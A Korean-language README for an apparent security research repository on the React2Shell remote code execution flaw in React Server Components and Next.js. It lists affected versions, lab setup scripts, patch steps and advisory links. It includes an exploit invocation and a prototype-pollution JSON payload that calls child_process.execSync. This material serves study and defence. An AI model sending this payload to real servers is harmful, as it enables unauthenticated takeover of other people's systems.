# React2Shell (CVE-2025-55182 / CVE-2025-66478) 연구

React Server Components의 치명적인 RCE 취약점 분석 및 재현 환경

## 취약점 개요

| 항목 | 내용 |
|------|------|
| **CVE** | CVE-2025-55182 (React), CVE-2025-66478 (Next.js) |
| **심각도** | CVSS 10.0 (Critical) |
| **유형** | 인증 없는 원격 코드 실행 (RCE) |
| **원인** | Flight 프로토콜 역직렬화 시 프로토타입 오염 |
| **발견자** | Lachlan Davidson |
| **공개일** | 2025년 12월 3일 |

## 영향받는 버전

### React
- react-server-dom-webpack: 19.0.0, 19.1.0, 19.1.1, 19.2.0
- react-server-dom-turbopack: 동일
- react-server-dom-parcel: 동일

### Next.js
- 15.0.4, 15.1.8, 15.2.5, 15.3.5, 15.4.7, 15.5.6, 16.0.6

## 파일 구조

```
├── exploit.py              # POC 익스플로잇 코드
├── payload.txt             # 페이로드 예시
├── setup.sh                # 취약 환경 구축 스크립트
├── run-servers.sh          # 서버 실행 스크립트
├── test-payloads.md        # 테스트 방법
├── React2Shell_분석.md      # 기술 분석
├── React2Shell_쉬운설명.md  # 초보자용 설명
├── POC_코드분석.md          # POC 코드 상세 분석
├── Flight_코드분석.md       # 취약 코드 분석
└── RSC_개발가이드.md        # React Server Components 개념
```

## 빠른 시작

### 1. 취약 환경 구축 (Ubuntu)

```bash
chmod +x setup.sh
./setup.sh
```

### 2. 서버 실행

```bash
chmod +x run-servers.sh
./run-servers.sh
```

- Next.js: http://localhost:3000
- React RSC: http://localhost:3001

### 3. 익스플로잇 테스트

```bash
python exploit.py http://localhost:3000 "id > /tmp/pwned.txt"
```

## 취약점 원리

```
1. Next-Action 헤더로 Server Action 트리거
2. Flight 프로토콜이 악성 JSON 역직렬화
3. 프로토타입 체인 접근 (검증 없음)
4. Function 생성자 획득
5. 임의 코드 실행 (RCE)
```

### 핵심 페이로드

```json
{
  "then": "$1:__proto__:then",
  "_response": {
    "_prefix": "require('child_process').execSync('명령어')",
    "_formData": {
      "get": "$1:constructor:constructor"
    }
  }
}
```

## 패치 방법

```bash
# Next.js
npm update next@latest

# 또는
npx fix-react2shell-next
```

### 패치된 코드

```javascript
// Before (취약)
return moduleExports[metadata[NAME]];

// After (패치)
if (hasOwnProperty.call(moduleExports, metadata[NAME])) {
   return moduleExports[metadata[NAME]];
}
```

## 참고 자료

- [React 공식 보안 권고](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [Next.js 보안 권고](https://nextjs.org/blog/CVE-2025-66478)
- [Datadog 분석](https://securitylabs.datadoghq.com/articles/cve-2025-55182-react2shell-remote-code-execution-react-server-components/)
- [Wiz 분석](https://www.wiz.io/blog/nextjs-cve-2025-55182-react2shell-deep-dive)

## 주의사항

⚠️ **이 자료는 교육 및 연구 목적으로만 사용하세요.**

- 허가 없는 시스템에 테스트하지 마세요
- 취약 환경은 격리된 네트워크에서만 운영하세요
- 테스트 후 인스턴스를 삭제하세요

## License

MIT License - 교육 및 연구 목적
